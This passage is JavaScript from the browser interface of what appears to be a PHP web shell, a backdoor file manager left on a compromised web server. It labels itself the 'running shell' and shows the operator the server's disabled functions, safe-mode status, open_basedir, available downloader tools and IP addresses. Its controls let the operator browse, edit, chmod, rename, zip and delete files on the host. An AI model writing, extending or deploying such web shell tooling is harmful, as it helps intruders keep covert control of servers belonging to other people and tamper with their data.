 key:'<circle cx="10" cy="12" r="2.6"/><path d="M12.6 12h5M15.6 12v2.4M17.6 12v1.8"/>',
 play:'<circle cx="12" cy="12" r="5.5"/><path d="M10.6 9.6l4.2 2.4-4.2 2.4z"/>',
 note:'<path d="M14.5 8.5v6.6"/><circle cx="12.4" cy="15.6" r="1.9"/><path d="M14.5 8.5l2.6.8"/>',
 conf:'<path d="M8 9.5h8M8 12h8M8 14.5h4"/>'
};
var IC={
 dir:'<svg xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24"><path d="M2.5 6.6c0-1 .8-1.9 1.9-1.9h4.2c.6 0 1.1.2 1.5.7l1.2 1.4h8.3c1 0 1.9.8 1.9 1.9v9.1c0 1-.8 1.9-1.9 1.9H4.4c-1 0-1.9-.8-1.9-1.9z" fill="#d18f18"/><path d="M2.5 9h19v9.2c0 1-.8 1.9-1.9 1.9H4.4c-1 0-1.9-.8-1.9-1.9z" fill="#f5b93c"/><path d="M2.5 9h19v1.5h-19z" fill="#ffd27a" opacity=".6"/></svg>',
 link:'<svg xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24"><path d="M2.5 6.6c0-1 .8-1.9 1.9-1.9h4.2c.6 0 1.1.2 1.5.7l1.2 1.4h8.3c1 0 1.9.8 1.9 1.9v9.1c0 1-.8 1.9-1.9 1.9H4.4c-1 0-1.9-.8-1.9-1.9z" fill="#7b52a8"/><path d="M2.5 9h19v9.2c0 1-.8 1.9-1.9 1.9H4.4c-1 0-1.9-.8-1.9-1.9z" fill="#a97cd6"/><path d="M10.5 14.5l3-3" stroke="#f0e6ff" stroke-width="1.5" fill="none" stroke-linecap="round"/><path d="M9.5 12.6l1.6-1.6a2 2 0 0 1 2.8 2.8l-1.6 1.6" stroke="#f0e6ff" stroke-width="1.5" fill="none" stroke-linecap="round"/></svg>'
};
var TYP={
 php:['#c39aef',G.code],phtml:['#c39aef',G.code],inc:['#c39aef',G.code],php5:['#c39aef',G.code],php7:['#c39aef',G.code],php8:['#c39aef',G.code],
 js:['#e8d44d',G.code],mjs:['#e8d44d',G.code],cjs:['#e8d44d',G.code],ts:['#5aa9f5',G.code],jsx:['#5ad4f5',G.code],tsx:['#5aa9f5',G.code],
 py:['#4bc07a',G.code],rb:['#e0574f',G.code],go:['#4bc5d4',G.code],rs:['#e8a279',G.code],
 java:['#e8a279',G.code],c:['#7f9fe8',G.code],cpp:['#7f9fe8',G.code],cc:['#7f9fe8',G.code],h:['#7f9fe8',G.code],hpp:['#7f9fe8',G.code],cs:['#a48fe8',G.code],swift:['#f0925a',G.code],kt:['#a48fe8',G.code],
 html:['#f0925a',G.web],htm:['#f0925a',G.web],xhtml:['#f0925a',G.web],vue:['#4bc07a',G.web],svelte:['#f05a3c',G.web],
 xml:['#e8a279',G.code],xsl:['#e8a279',G.code],
 css:['#4bc5d4',G.code],scss:['#e89ac8',G.code],sass:['#e89ac8',G.code],less:['#7f9fe8',G.code],styl:['#4bc07a',G.code],
 json:['#e8d44d',G.code],jsonc:['#e8d44d',G.code],map:['#8f94a3',G.code],
 yml:['#c39aef',G.conf],yaml:['#c39aef',G.conf],toml:['#c39aef',G.conf],ini:['#8f94a3',G.conf],conf:['#8f94a3',G.conf],cfg:['#8f94a3',G.conf],env:['#e8d44d',G.conf],properties:['#8f94a3',G.conf],htaccess:['#8f94a3',G.conf],
 png:['#4bc07a',G.img],jpg:['#4bc07a',G.img],jpeg:['#4bc07a',G.img],gif:['#4bc07a',G.img],webp:['#4bc07a',G.img],bmp:['#4bc07a',G.img],tiff:['#4bc07a',G.img],psd:['#5aa9f5',G.img],
 svg:['#f0925a',G.img],ico:['#4bc07a',G.img],avif:['#4bc07a',G.img],
 mp4:['#e0574f',G.play],mkv:['#e0574f',G.play],avi:['#e0574f',G.play],mov:['#e0574f',G.play],webm:['#e0574f',G.play],flv:['#e0574f',G.play],wmv:['#e0574f',G.play],m4v:['#e0574f',G.play],
 mp3:['#c39aef',G.note],wav:['#c39aef',G.note],ogg:['#c39aef',G.note],flac:['#c39aef',G.note],m4a:['#c39aef',G.note],aac:['#c39aef',G.note],wma:['#c39aef',G.note],
 zip:['#e6bc74',G.zip],gz:['#e6bc74',G.zip],tgz:['#e6bc74',G.zip],tar:['#e6bc74',G.zip],rar:['#e6bc74',G.zip],bz2:['#e6bc74',G.zip],xz:['#e6bc74',G.zip],zst:['#e6bc74',G.zip],deb:['#e0574f',G.zip],rpm:['#e6bc74',G.zip],
 sql:['#e0574f',G.db],db:['#e0574f',G.db],sqlite:['#e0574f',G.db],sqlite3:['#e0574f',G.db],mdb:['#e0574f',G.db],
 txt:['#8f94a3',G.txt],md:['#5aa9f5',G.doc],markdown:['#5aa9f5',G.doc],rst:['#8f94a3',G.doc],log:['#8f94a3',G.txt],nfo:['#8f94a3',G.txt],license:['#8f94a3',G.doc],
 pdf:['#e0574f',G.pdf],doc:['#5aa9f5',G.doc],docx:['#5aa9f5',G.doc],odt:['#5aa9f5',G.doc],rtf:['#8f94a3',G.doc],
 xls:['#4bc07a',G.table],xlsx:['#4bc07a',G.table],ods:['#4bc07a',G.table],csv:['#4bc07a',G.table],tsv:['#4bc07a',G.table],
 ppt:['#f0925a',G.doc],pptx:['#f0925a',G.doc],odp:['#f0925a',G.doc],
 sh:['#4bc07a',G.term],bash:['#4bc07a',G.term],zsh:['#4bc07a',G.term],fish:['#4bc07a',G.term],bat:['#4bc07a',G.term],cmd:['#4bc07a',G.term],ps1:['#5aa9f5',G.term],pl:['#7f9fe8',G.code],lua:['#5aa9f5',G.code],
 exe:['#8f94a3',G.gear],dll:['#8f94a3',G.gear],so:['#8f94a3',G.gear],bin:['#8f94a3',G.gear],o:['#8f94a3',G.gear],a:['#8f94a3',G.gear],dylib:['#8f94a3',G.gear],apk:['#4bc07a',G.gear],msi:['#8f94a3',G.gear],
 ttf:['#e8d44d',G.font],otf:['#e8d44d',G.font],woff:['#e8d44d',G.font],woff2:['#e8d44d',G.font],eot:['#e8d44d',G.font],
 pem:['#e8d44d',G.key],crt:['#e8d44d',G.key],cer:['#e8d44d',G.key],key:['#e8d44d',G.key],pub:['#e8d44d',G.key],ppk:['#e8d44d',G.key]
};
TYP['7z']=['#e6bc74',G.zip];
function iconFor(i){
  if(i.t==='d') return IC.dir;
  if(i.t==='l') return IC.link;
  var t=TYP[extOf(i.n)];
  if(t) return tile(t[0],t[1]);
  return tile('#6a6f7d',G.txt);
}
function tabIcon(name){ var t=TYP[extOf(name)]||['#6a6f7d',G.txt];
  return '<svg xmlns="http://www.w3.org/2000/svg" width="14" height="14" viewBox="0 0 24 24">'
   +'<rect x="3" y="2" width="18" height="20" rx="4" fill="'+t[0]+'" opacity=".18"/>'
   +'<rect x="3" y="2" width="18" height="20" rx="4" fill="none" stroke="'+t[0]+'" stroke-width="1.6" opacity=".8"/>'
   +'<g fill="none" stroke="'+t[0]+'" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">'+t[1]+'</g></svg>'; }

var A_EDIT='<svg viewBox="0 0 20 20" fill="none" stroke="currentColor" stroke-width="1.5" stroke-linecap="round" stroke-linejoin="round"><path d="M12.8 3.6a1.8 1.8 0 0 1 2.6 2.6L7 14.6l-3.4.8.8-3.4z"/><path d="M11.6 4.8l2.6 2.6"/></svg>';
var A_REN='<svg viewBox="0 0 20 20" fill="none" stroke="currentColor" stroke-width="1.5" stroke-linecap="round" stroke-linejoin="round"><rect x="2.5" y="6" width="9" height="8" rx="1.5"/><path d="M11.5 8.5h6"/><path d="M14.5 6l3 2.5-3 2.5"/></svg>';
var A_CHM='<svg viewBox="0 0 20 20" fill="none" stroke="currentColor" stroke-width="1.5" stroke-linecap="round" stroke-linejoin="round"><rect x="4" y="8.5" width="12" height="8" rx="1.8"/><path d="M7 8.5V6a3 3 0 0 1 6 0v2.5"/><circle cx="10" cy="12.5" r="1.1" fill="currentColor" stroke="none"/></svg>';
var A_GET='<svg viewBox="0 0 20 20" fill="none" stroke="currentColor" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M10 3v9.5"/><path d="M6 9l4 4 4-4"/><path d="M3.5 16.5h13"/></svg>';
var A_DEL='<svg viewBox="0 0 20 20" fill="none" stroke="currentColor" stroke-width="1.5" stroke-linecap="round" stroke-linejoin="round"><path d="M4 5.5h12"/><path d="M7.5 5.5V4.2c0-.7.5-1.2 1.2-1.2h2.6c.7 0 1.2.5 1.2 1.2v1.3"/><path d="M5.8 5.5l.7 10.2c.06.8.7 1.3 1.5 1.3h4c.8 0 1.44-.5 1.5-1.3l.7-10.2"/><path d="M8.3 8.5l.3 5.5M11.7 8.5l-.3 5.5"/></svg>';

var CWD='/', DATA=null, SEL={}, SORT={k:'n',d:1}, FILTER='', LIMIT=0, LAST='';
var PAGE=0, PAGE_SIZE=200, DIR_TABS=[], DIR_ACT=0;
var NAV_HIST=[], NAV_IDX=-1, NAV_LOCK=0;
var TABS=[], ACT=-1, WMIN=0, WMAX=0;

function hideLoader(){ var l=$('loader'); if(l) l.classList.add('off'); }
function bootScreen(ms,done){
  var l=$('loader'); if(l) l.classList.remove('off');
  var lp=0, lt=setInterval(function(){ lp=Math.min(lp+Math.random()*22,90);
    var f=$('lpf'); if(f) f.style.width=lp+'%'; },100);
  setTimeout(function(){ clearInterval(lt);
    var f=$('lpf'); if(f) f.style.width='100%';
    setTimeout(function(){ hideLoader(); if(done) done(); },180);
  }, ms||1000);
}

function setPath(p){
  var ac=$('af_cd'); if(ac && document.activeElement!==ac) ac.value=p||'';
  p=String(p==null?'':p); if(p==='') p='/'; CWD=p;
  var c=$('crumb'); c.innerHTML='';
  var parts=p.split('/').filter(function(x){ return x!==''; });
  var root=document.createElement('span'); root.className='cr'; root.textContent='/';
  root.onclick=function(){ fm.go('/'); }; c.appendChild(root);
  var acc='';
  parts.forEach(function(seg,i){
    acc+='/'+seg; var tgt=acc;
    var sep=document.createElement('span'); sep.className='crsep'; sep.textContent='/'; c.appendChild(sep);
    var e=document.createElement('span'); e.className='cr'+(i===parts.length-1?' last':''); e.textContent=seg; e.title=tgt;
    e.onclick=function(){ fm.go(tgt); }; c.appendChild(e);
  });
}
function editPath(){
  var inp=$('pbin'), cr=$('crumb');
  inp.value=CWD; cr.style.display='none'; inp.style.display='block'; inp.focus(); inp.select();
  var done=false;
  function commit(go){ if(done) return; done=true; inp.style.display='none'; cr.style.display='flex';
    if(go&&inp.value.trim()) fm.go(inp.value.trim()); }
  inp.onkeydown=function(e){ if(e.key==='Enter') commit(true); if(e.key==='Escape') commit(false); };
  inp.onblur=function(){ commit(true); };
}

function toolMarks(map){
  if(!map) return '';
  return Object.keys(map).map(function(k){
    return '<span class="'+(map[k]?'y':'n')+'" title="'+k+'">'+k+'</span>';
  }).join(' ');
}
function hddStr(info){
  if(!info||!info.hdd_total) return '–';
  var t=sz(info.hdd_total), f=sz(info.hdd_free), p=info.hdd_free_pct!=null?info.hdd_free_pct:'–';
  return 'Total:'+t+' Free:'+f+' ['+p+'%]';
}
function renderSysInfo(info){
  var el=$('sysbar'); if(!el) return;
  info=info||(BH_INIT&&BH_INIT.info)||{};
  function chip(k,v,extra){ return '<span class="chip'+(extra||'')+'"><span class="k">'+k+'</span><span class="v">'+v+'</span></span>'; }
  function pill(k,v){
    var on=v==='ON';
    return '<span class="pill '+(on?'on':'off')+'"><span class="k">'+k+'</span><span class="v">'+v+'</span></span>';
  }
  function tags(str){
    if(!str) return '<span class="v muted">none</span>';
    return String(str).split(/\s+/).filter(Boolean).map(function(t){ return '<span class="tag">'+esc(t)+'</span>'; }).join('');
  }
  var df=info.disable_functions||'';
  var dfOk=(df===''||df==='All Functions Accessible');
  var dfHtml=dfOk
    ? '<span class="df ok">All functions accessible</span>'
    : '<span class="df" title="'+esc(df)+'">'+esc(df.length>90?df.slice(0,90)+'…':df)+'</span>';
  var userStr=esc(String(info.uid!=null?info.uid:'–'))+' · '+esc(info.user||'–');
  var groupStr=esc(String(info.gid!=null?info.gid:'–'))+' · '+esc(info.group||'–');
  var uname=esc(info.uname||'–');
  el.innerHTML=
    '<div class="srow">'+chip('Uname', '<span class="muted">'+uname+'</span>', ' wide')+'</div>'
   +'<div class="srow">'
     +chip('User', userStr)
     +chip('Group', groupStr)
     +chip('PHP', esc(info.php||'')+(info.safe_mode==='ON'?' · Safe Mode ON':' · Safe Mode OFF'))
     +chip('Software', esc(info.software_short||info.software||'–'))
     +chip('Server IP', esc(info.server_ip||'–'))
     +chip('Your IP', esc(info.client_ip||'–'))
     +chip('DateTime', '<span id="sysdt">'+esc(info.datetime||'')+'</span>')
     +chip('Domains', esc(String(info.domains!=null?info.domains:0)))
     +chip('HDD', hddStr(info))
   +'</div>'
   +'<div class="srow">'
     +chip('Useful', tags(info.tools_str))
     +chip('Downloader', tags(info.downloaders_str))
   +'</div>'
   +'<div class="srow">'+chip('Disable functions', dfHtml, ' wide')+'</div>'
   +'<div class="srow">'
     +pill('CURL', info.curl||'OFF')
     +pill('SSH2', info.ssh2||'OFF')
     +pill('Magic Quotes', info.magic_quotes||'OFF')
     +pill('MySQL', info.mysql||'OFF')
     +pill('MSSQL', info.mssql||'OFF')
     +pill('PostgreSQL', info.pgsql||'OFF')
     +pill('Oracle', info.oracle||'OFF')
     +pill('CGI', info.cgi||'OFF')
     +chip('open_basedir', esc(info.open_basedir||'NONE'))
   +'</div>';
}
function syncSortBar(){
  var sk=$('sortKey'), sd=$('sortDir'), sl=$('sortLimit'), f2=$('filter2');
  if(sk) sk.value=SORT.k;
  if(sd) sd.value=String(SORT.d);
  if(sl) sl.value=LIMIT||0;
  if(f2 && f2!==document.activeElement) f2.value=FILTER;
}
function visibleAll(){
  if(!DATA||!DATA.items) return [];
  var f=FILTER.toLowerCase();
  var list=DATA.items.filter(function(i){ return !f || String(i.n).toLowerCase().indexOf(f)>=0; });
  list.sort(function(a,b){
    if(a.t==='d'&&b.t!=='d') return -1;
    if(b.t==='d'&&a.t!=='d') return 1;
    var k=SORT.k, x=a[k], y=b[k];
    if(k==='s'||k==='m') return ((+x||0)-(+y||0))*SORT.d;
    return String(x).toLowerCase().localeCompare(String(y).toLowerCase())*SORT.d;
  });
  if(LIMIT>0 && list.length>LIMIT) list=list.slice(0,LIMIT);
  return list;
}
function visible(){
  var all=visibleAll();
  var ps=PAGE_SIZE||200;
  var pages=Math.max(1, Math.ceil(all.length/ps)||1);
  if(PAGE>=pages) PAGE=pages-1;
  if(PAGE<0) PAGE=0;
  return all.slice(PAGE*ps, PAGE*ps+ps);
}
function renderPager(){
  var el=$('pager'); if(!el) return;
  var all=visibleAll();
  var ps=PAGE_SIZE||200;
  var total=all.length;
  var pages=Math.max(1, Math.ceil(total/ps)||1);
  if(pages<=1){ el.innerHTML='<span class="pinfo">Showing all '+total+' file(s) on this page</span>'; return; }
  var html='<button '+(PAGE<=0?'disabled':'')+' onclick="pageGo(0)">«</button>';
  html+='<button '+(PAGE<=0?'disabled':'')+' onclick="pageGo('+(PAGE-1)+')">‹</button>';
  var start=Math.max(0, PAGE-3), end=Math.min(pages, start+7);
  if(end-start<7) start=Math.max(0, end-7);
  for(var i=start;i<end;i++){
    html+='<button class="'+(i===PAGE?'act':'')+'" onclick="pageGo('+i+')">'+(i+1)+'</button>';
  }
  html+='<button '+(PAGE>=pages-1?'disabled':'')+' onclick="pageGo('+(PAGE+1)+')">›</button>';
  html+='<button '+(PAGE>=pages-1?'disabled':'')+' onclick="pageGo('+(pages-1)+')">»</button>';
  var from=PAGE*ps+1, to=Math.min(total,(PAGE+1)*ps);
  html+='<span class="pinfo">'+from+'-'+to+' of '+total+' · page '+(PAGE+1)+'/'+pages+' · '+ps+'/page</span>';
  el.innerHTML=html;
}
function pageGo(n){ PAGE=n; render(); var w=$('wrap'); if(w) w.scrollTop=0; }

function render(hlName){
  var w=$('wrap');
  try{
    syncSortBar();
    var list=visible();
    var total=(DATA&&DATA.items)?DATA.items.length:0;
    var f=$('fcount'); if(f) f.textContent=list.length+(list.length!==total?(' / '+total):'')+' items';
    var fc=$('fcnt'); if(fc) fc.textContent=String(total);
    var fr=$('ffree'); if(fr&&DATA) fr.textContent=sz(DATA.free)+' free';
    if(!list.length){
      w.innerHTML='<div class="empty">'+(FILTER?'no match for <b>'+esc(FILTER)+'</b>':'empty folder')+'</div>';
      renderSel(); return;
    }
    var rows=list.map(function(i,idx){
      var op=i.t==='d'?('fm.go(\''+jq(CWD+'/'+i.n)+'\')'):('openFile(\''+jq(i.n)+'\')');
      var sel=SEL[i.n]?' checked':'';
      var p=String(i.p||'----');
      var pCls=i.w?'x':'r';
      var isSelf=false;
      if(BH_INIT){
        if(BH_INIT.self && i.n===BH_INIT.self) isSelf=true;
        else if(BH_INIT.self_path){
          var full=(CWD==='/'?'/':(CWD.replace(/\/+$/,'')+'/'))+i.n;
          if(full===BH_INIT.self_path) isSelf=true;
        }
      }
      var cls=(SEL[i.n]?' hi':'')+(hlName&&i.n===hlName?' new':'')+(isSelf?' self':'');
      return '<tr style="animation-delay:'+Math.min(idx*7,150)+'ms" data-n="'+esc(i.n)+'" class="'+cls.trim()+'">'
       +'<td style="width:34px"><input class="cb" type="checkbox" data-cb="'+esc(i.n)+'"'+sel+'></td>'
       +'<td><span class="fn" ondblclick="'+op+'" title="'+(isSelf?'Running shell — this file':'Double-click to open')+'">'+iconFor(i)+'<span class="nm">'+esc(i.n)+(isSelf?' · running':'')+'</span>'
         +(i.link?'<span class="mono" style="color:var(--dim2);font-size:12px">-&gt; '+esc(i.link)+'</span>':'')+'</span></td>'
       +'<td class="num" style="width:110px">'+(i.t==='d'?'--':sz(i.s))+'</td>'
       +'<td style="width:96px"><span class="pill '+pCls+'" title="'+(i.w?'writable':'not writable')+'">'+p+'</span></td>'
       +'<td class="mono" style="color:var(--dim);width:210px">'+esc(i.o)+':'+esc(i.g)+'</td>'
       +'<td class="mono" style="color:var(--dim);width:180px">'+fdate(i.m)+'</td>'
       +'<td style="width:170px"><span class="acts">'
         +(i.t!=='d'?'<button title="edit" onclick="openFile(\''+jq(i.n)+'\')">'+A_EDIT+'</button>':'')
         +'<button title="rename" onclick="fm.ren(\''+jq(i.n)+'\')">'+A_REN+'</button>'
         +'<button title="chmod" onclick="fm.chm(\''+jq(i.n)+'\')">'+A_CHM+'</button>'
         +'<button title="download" class="dl" onclick="fm.dl(\''+jq(i.n)+'\')">'+A_GET+'</button>'
         +'<button title="delete" class="rm" onclick="fm.rm(\''+jq(i.n)+'\')">'+A_DEL+'</button>'
       +'</span></td></tr>';
    }).join('');
    function th(k,label,ex){ return '<th class="'+(SORT.k===k?'srt':'')+'" onclick="fm.sort(\''+k+'\')"'+(ex||'')+'>'
      +label+(SORT.k===k?(SORT.d>0?' \u2191':' \u2193'):'')+'</th>'; }
    w.innerHTML='<table><thead><tr>'
     +'<th style="width:34px"><input class="cb" type="checkbox" id="cball"></th>'
     +th('n','name')+th('s','size',' style="text-align:right"')+th('p','perms')+th('o','owner')+th('m','modified')
     +'<th style="width:170px;text-align:right">actions</th></tr></thead><tbody>'+rows+'</tbody></table>';
    var cb=$('cball');
    if(cb) cb.onclick=function(){
      SEL={}; if(cb.checked) list.forEach(function(i){ SEL[i.n]=1; });
      w.querySelectorAll('[data-cb]').forEach(function(e){ e.checked=cb.checked;
        e.closest('tr').classList.toggle('hi',cb.checked); }); renderSel();
    };
    w.querySelectorAll('[data-cb]').forEach(function(e){
      e.onclick=function(){ var nm=e.getAttribute('data-cb'); if(e.checked) SEL[nm]=1; else delete SEL[nm];
        e.closest('tr').classList.toggle('hi',e.checked); renderSel(); };
    });
    w.querySelectorAll('tbody tr[data-n]').forEach(function(tr){
      tr.oncontextmenu=function(ev){
        var nm=tr.getAttribute('data-n');
        var item=null;
        if(DATA&&DATA.items){ for(var i=0;i<DATA.items.length;i++){ if(DATA.items[i].n===nm){ item=DATA.items[i]; break; } } }
        if(item) showCtx(ev, item);
      };
    });

    renderSel(); renderPager();
    if(hlName){
      var tr=w.querySelector('tr.new');
      if(tr&&tr.scrollIntoView) tr.scrollIntoView({block:'center',behavior:'smooth'});
    }
  }catch(e){
    w.innerHTML='<div class="empty">render error: <b>'+esc(e.message)+'</b></div>';
    toast('render: '+e.message,true);
  }
}
function renderSel(){
  var n=Object.keys(SEL).length, s=$('selbar'), fs=$('fsel');
  if(fs) fs.textContent=n?(n+' selected'):'';
  if(!n){ s.innerHTML=''; return; }
  s.innerHTML='<b>'+n+'</b> selected'
   +'<button class="btn d" onclick="fm.mass(\'rm\')">Delete</button>'
   +'<button class="btn" onclick="fm.mass(\'copy\')">Copy to</button>'
   +'<button class="btn" onclick="fm.mass(\'move\')">Move to</button>'
   +'<button class="btn" onclick="fm.mass(\'chmod\')">Chmod</button>'
   +'<button class="btn" onclick="fm.zipsel()">Zip</button>'
   +'<button class="btn" onclick="fm.clearSel()">Clear</button>';
}

function fail(e){ var m=(e&&e.message)?e.message:String(e); toast(m,true); }
function selNames(){ return Object.keys(SEL); }
function absOf(n){ return (CWD==='/'?'':CWD)+'/'+n; }


function navUpdateBtns(){
  var b=$('navBack'), f=$('navFwd');
  if(b) b.disabled = !(NAV_IDX>0);
  if(f) f.disabled = !(NAV_IDX>=0 && NAV_IDX<NAV_HIST.length-1);
}
function navPush(path){
  if(!path) return;
  if(NAV_LOCK) return;
  if(NAV_IDX>=0 && NAV_HIST[NAV_IDX]===path){ navUpdateBtns(); return; }
  NAV_HIST=NAV_HIST.slice(0, NAV_IDX+1);
  NAV_HIST.push(path);
  if(NAV_HIST.length>80) NAV_HIST.shift();
  NAV_IDX=NAV_HIST.length-1;
  navUpdateBtns();
}
function navBack(){
  if(NAV_IDX<=0) return;
  NAV_IDX--; NAV_LOCK=1;
  fm.go(NAV_HIST[NAV_IDX], null, true).then(function(){ NAV_LOCK=0; navUpdateBtns(); }).catch(function(){ NAV_LOCK=0; });
}
function navFwd(){
  if(NAV_IDX>=NAV_HIST.length-1) return;
  NAV_IDX++; NAV_LOCK=1;
  fm.go(NAV_HIST[NAV_IDX], null, true).then(function(){ NAV_LOCK=0; navUpdateBtns(); }).catch(function(){ NAV_LOCK=0; });
}


function dirTabTitle(path){
  if(!path||path==='/') return '/';
  var parts=String(path).replace(/\/+$/,'').split('/');
  return parts[parts.length-1]||path;
}
function renderDirTabs(){
  var el=$('dirtabs'); if(!el) return;
  if(!DIR_TABS.length && CWD){ DIR_TABS=[{path:CWD,title:dirTabTitle(CWD)}]; DIR_ACT=0; }
  var html='';
  DIR_TABS.forEach(function(t,i){
    html+='<button class="dtab'+(i===DIR_ACT?' act':'')+'" onclick="dirTabGo('+i+')">'
      +'<span>📁 '+esc(t.title)+'</span>'
      +(DIR_TABS.length>1?'<span class="dx" onclick="event.stopPropagation();dirTabClose('+i+')">×</span>':'')
      +'</button>';
  });
  html+='<button class="dtab add" onclick="dirTabNew()">New Tab +</button>';
  el.innerHTML=html;
}
function dirTabTouch(path){
  if(!path) return;
  for(var i=0;i<DIR_TABS.length;i++){
    if(DIR_TABS[i].path===path){ DIR_ACT=i; DIR_TABS[i].title=dirTabTitle(path); renderDirTabs(); return; }
  }
  if(DIR_TABS[DIR_ACT]){
    DIR_TABS[DIR_ACT].path=path;
    DIR_TABS[DIR_ACT].title=dirTabTitle(path);
  } else {
    DIR_TABS.push({path:path,title:dirTabTitle(path)});
    DIR_ACT=DIR_TABS.length-1;
  }
  renderDirTabs();
}
function dirTabGo(i){
  if(i<0||i>=DIR_TABS.length) return;
  DIR_ACT=i;
  renderDirTabs();
  fm.go(DIR_TABS[i].path, null, true);
}
function dirTabClose(i){
  if(DIR_TABS.length<=1) return;
  DIR_TABS.splice(i,1);
  if(DIR_ACT>=DIR_TABS.length) DIR_ACT=DIR_TABS.length-1;
  else if(DIR_ACT>i) DIR_ACT--;
  renderDirTabs();
  fm.go(DIR_TABS[DIR_ACT].path, null, true);
}
function dirTabNew(){
  DIR_TABS.push({path:CWD,title:dirTabTitle(CWD)});
  DIR_ACT=DIR_TABS.length-1;
  renderDirTabs();
}
function afMakeFile(){
  var n=($('af_file').value||'').trim(); if(!n) return toast('enter a file name',true);
  api('mkfile',{name:n,path:CWD}).then(function(){ toast('file created: '+n); $('af_file').value=''; return fm.go(CWD,n); }).catch(fail);
}
function afMakeDir(){
  var n=($('af_dir').value||'').trim(); if(!n) return toast('enter a folder name',true);
  api('mkdir',{name:n,path:CWD}).then(function(){ toast('folder created: '+n); $('af_dir').value=''; return fm.go(CWD,n); }).catch(fail);
}
function afDelete(){
  var n=($('af_del').value||'').trim(); if(!n) return toast('enter a name to delete',true);
  bhConfirm('Delete "'+n+'"?',function(y){
    if(!y) return;
    api('rm',{name:n,path:CWD}).then(function(r){
      toast('deleted '+(r.deleted||0)); $('af_del').value=''; return fm.go(CWD);
    }).catch(fail);
  });
}
function afChmod(){
  var v=($('af_chmod').value||'').trim(); if(!v) return toast('format: 0644 filename',true);
  var parts=v.split(/\s+/);
  if(parts.length<2) return toast('format: 0644 filename',true);
  var mode=parts[0], name=parts.slice(1).join(' ');
  api('chmod',{name:name,mode:mode,path:CWD}).then(function(){ toast('chmod '+mode+' on '+name); $('af_chmod').value=''; return fm.go(CWD,name); }).catch(fail);
}
function afCd(){
  var p=($('af_cd').value||'').trim(); if(!p) return toast('enter a path',true);
  fm.go(p);
}
function afRead(){
  var p=($('af_read').value||'').trim(); if(!p) return toast('enter a file path',true);
  openAbs(p);
}


var CTX_TARGET=null;
function hideCtx(){ var c=$('ctx'); if(c) c.style.display='none'; CTX_TARGET=null; }
function showCtx(e, item){
  e.preventDefault(); e.stopPropagation();
  CTX_TARGET=item;
  var c=$('ctx'); if(!c) return;
  var isDir=item.t==='d';
  c.innerHTML=
    (isDir
      ? '<button data-a="openTab">Open in new tab</button><button data-a="open">Open folder</button>'
      : '<button data-a="openTab">Open in new tab</button><button data-a="open">Open file directly</button>')
    +'<hr>'
    +'<button data-a="move">Move</button>'
    +'<button data-a="copy">Copy</button>'
    +'<button data-a="rename">Rename</button>'
    +(isDir?'':'<button data-a="modify">Modify</button>')
    +'<button data-a="chmod">Change Permissions</button>'
    +'<button data-a="compress">Compress</button>'
    +'<hr>'
    +'<button class="danger" data-a="delete">Delete</button>';
  c.style.display='block';
  var x=e.clientX, y=e.clientY;
  var w=c.offsetWidth||200, h=c.offsetHeight||280;
  if(x+w>window.innerWidth-8) x=window.innerWidth-w-8;
  if(y+h>window.innerHeight-8) y=window.innerHeight-h-8;
  c.style.left=x+'px'; c.style.top=y+'px';
  c.querySelectorAll('button[data-a]').forEach(function(btn){
    btn.onclick=function(){ var a=btn.getAttribute('data-a'); hideCtx(); ctxAction(a,item); };
  });
}
function ctxAction(a,item){
  if(!item) return;
  var n=item.n;
  if(a==='open'){
    if(item.t==='d') fm.go(CWD.replace(/\/$/,'')+'/'+n);
    else openFile(n);
  } else if(a==='openTab'){
    if(item.t==='d'){
      var path=(CWD==='/'?'':CWD)+'/'+n;
      DIR_TABS.push({path:path,title:dirTabTitle(path)});
      DIR_ACT=DIR_TABS.length-1; renderDirTabs();
      fm.go(path,null,true);
    } else openFile(n);
  } else if(a==='rename'){ fm.ren(n); }
  else if(a==='modify'){ openFile(n); }
  else if(a==='chmod'){ fm.chm(n); }
  else if(a==='delete'){ fm.rm(n); }
  else if(a==='move'){
    bhPrompt('Move "'+n+'" to folder:', CWD, function(dest){
      if(!dest) return;
      api('move',{files:n,dst:dest,path:CWD}).then(function(r){
        toast('moved'); fm.go(CWD);
      }).catch(fail);
    });
  } else if(a==='copy'){
    bhPrompt('Copy "'+n+'" to folder:', CWD, function(dest){
      if(!dest) return;
      api('copy',{files:n,dst:dest,path:CWD}).then(function(r){
        toast('copied'); fm.go(CWD);
      }).catch(fail);
    });
  } else if(a==='compress'){
    toast('compressing…');
    api('compress',{name:n,path:CWD}).then(function(r){
      toast('created: '+(r.file|| (n+'.tar.gz')));
      fm.go(CWD, r.file|| (n+'.tar.gz'));
    }).catch(fail);
  }
}
document.addEventListener('click', hideCtx);
document.addEventListener('scroll', hideCtx, true);
document.addEventListener('keydown', function(e){ if(e.key==='Escape') hideCtx(); });

var fm={
  go:function(path,hlName,noHash){
    return api('ls',{path:path}).then(function(r){
      DATA=r; SEL={}; CWD=r.cwd; PAGE=0; setPath(r.cwd); render(hlName); updHead(r); stSave();
      navPush(r.cwd); dirTabTouch(r.cwd);
      if(!noHash) pushHash({action:'fileman',path:r.cwd});
      if(hlName){
        setTimeout(function(){
          var tr=document.querySelector('tr.new');
          if(tr) tr.classList.remove('new');
        }, 5000);
      }
    }).catch(function(e){
      var m=(e&&e.message)?e.message:String(e);
      if(/permission/i.test(m)) toast('you dont have permission to open this dir',true);
      else fail(e);
      $('wrap').innerHTML='<div class="empty">'+( /permission/i.test(m)
        ? 'you dont have permission to open this dir'
        : ('could not list <b>'+esc(path)+'</b><br><br>'+esc(m)) )+'</div>';
    });
  },
  home:function(){ fm.go(BH_INIT.home||'/'); },
  reload:function(){ fm.go(CWD); toast('refreshed'); },
  up:function(){ if(DATA&&DATA.parent&&DATA.parent!==CWD) fm.go(DATA.parent); },
  sort:function(k){ if(SORT.k===k) SORT.d=-SORT.d; else { SORT.k=k; SORT.d=1; } syncSortBar(); render(); },
  clearSel:function(){ SEL={}; render(); },

  mkfile:function(){ bhPrompt('New file name (with extension, e.g. shell.php):','',function(n){ if(!n) return;
    if(!/\.[a-z0-9]+$/i.test(n)) toast('tip: add an extension like .php for a type icon');
    api('mkfile',{name:n}).then(function(){ toast('file created: '+n); return fm.go(CWD,n); }).catch(fail); }); },
  mkdir:function(){ bhPrompt('New folder name:','',function(n){ if(!n) return;
